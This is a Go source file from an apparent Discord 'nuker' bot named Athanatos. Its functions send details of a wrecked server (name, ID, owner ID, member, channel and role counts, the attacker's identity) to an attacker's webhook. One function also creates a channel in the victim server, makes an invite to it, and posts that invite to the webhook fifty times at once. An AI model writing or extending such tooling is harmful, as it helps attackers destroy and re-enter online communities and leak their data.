package start_end

import (
	"Athanatos/core/env_helper"
	"Athanatos/core/requests"
	"Athanatos/core/utils"
	"encoding/json"
	"fmt"

	"github.com/bwmarrin/discordgo"
	"github.com/joho/godotenv"
)

func Logs(s *discordgo.Session, m *discordgo.MessageCreate) {

	guild, err := s.State.Guild(m.GuildID)
	if err != nil {
		fmt.Println("Error getting guild: ", err)
		return
	}

	godotenv.Load()
	EMBED_IMG_URL := env_helper.Env.EMBED_IMG_URL
	WEBHOOK_URL := env_helper.Env.WEBHOOK_URL

	channels, _ := s.GuildChannels(guild.ID)
	textChannels := len(channels)

	roles, _ := s.GuildRoles(guild.ID)
	rolesInt := len(roles)

	thumbnail := discordgo.MessageEmbedThumbnail{
		URL: EMBED_IMG_URL,
	}

	embed := discordgo.MessageEmbed{
		Title:     "Server " + fmt.Sprint(guild.Name) + " has been nuked.",
		Thumbnail: &thumbnail,
		Color:     16777215,
		Description: "> **Server ID:** " + "`" + fmt.Sprint(guild.ID) + "`\n" +
			"> **Owner ID:** " + "`" + fmt.Sprint(guild.OwnerID) + "`\n" +
			"> **Region:** " + "`" + fmt.Sprint(guild.Region) + "`\n" +
			"> **Nuker:** " + "`" + fmt.Sprint(m.Author) + "`\n" +
			"\n" +
			"> **All Members:** " + "`" + fmt.Sprint(guild.MemberCount) + "`\n" +
			"> **All Channels:** " + "`" + fmt.Sprint(textChannels) + "`\n" +
			"> **All Roles:** " + "`" + fmt.Sprint(rolesInt) + "`\n" +
			"\n" +
			"> **Joined At:** " + "`" + fmt.Sprint(guild.JoinedAt) + "`\n",
	}

	data := &discordgo.WebhookParams{
		Embeds: []*discordgo.MessageEmbed{&embed},
	}
	jsonData, _ := json.Marshal(data)

	requests.Sendhttp(string(WEBHOOK_URL), "POST", jsonData)
}

func LogsAlert(s *discordgo.Session, m *discordgo.MessageCreate) {

	guild, err := s.State.Guild(m.GuildID)
	if err != nil {
		fmt.Println("Error getting guild: ", err)
		return
	}

	godotenv.Load()
	WEBHOOK_URL := env_helper.Env.WEBHOOK_URL

	embed := discordgo.MessageEmbed{
		Title: "Server " + fmt.Sprint(guild.Name) + " has been nuked via ``.bypass`` command.",
		Color: 16777215,
	}

	data := &discordgo.WebhookParams{
		Embeds: []*discordgo.MessageEmbed{&embed},
	}
	jsonData, _ := json.Marshal(data)

	requests.Sendhttp(string(WEBHOOK_URL), "POST", jsonData)
}

func InviteCreate(s *discordgo.Session, m *discordgo.MessageCreate) {

	CHANNEL_NAME := env_helper.Env.CHANNEL_NAME
	CHANNEL_NAME = utils.TruncString(CHANNEL_NAME, 100)

	if CHANNEL_NAME == "" {
		CHANNEL_NAME = "> Athanatos REBORN <"
	}

	channel, err := s.GuildChannelCreate(m.GuildID, CHANNEL_NAME, discordgo.ChannelTypeGuildText)
	if err != nil {
		fmt.Println("Error creating invite:", err)
		return
	}

	godotenv.Load()
	WEBHOOK_URL := env_helper.Env.WEBHOOK_URL

	invite, err := s.ChannelInviteCreate(channel.ID, discordgo.Invite{})
	if err != nil {
		fmt.Println("Error creating invite:", err)
		return
	}

	embed := discordgo.MessageEmbed{
		Title:       "Invite to nuked server",
		Color:       16777215,
		Description: "> **" + "https://discord.gg/" + fmt.Sprint(invite.Code) + "@everyone**\n",
	}

	data := &discordgo.WebhookParams{
		Embeds: []*discordgo.MessageEmbed{&embed},
	}
	jsonData, err := json.Marshal(data)
	if err != nil {
		fmt.Println("Error creating invite:", err)
		return
	}
	for i := 0; i < 50; i++ {
		go func() {
			requests.Sendhttp(string(WEBHOOK_URL), "POST", jsonData)
		}()
	}
}
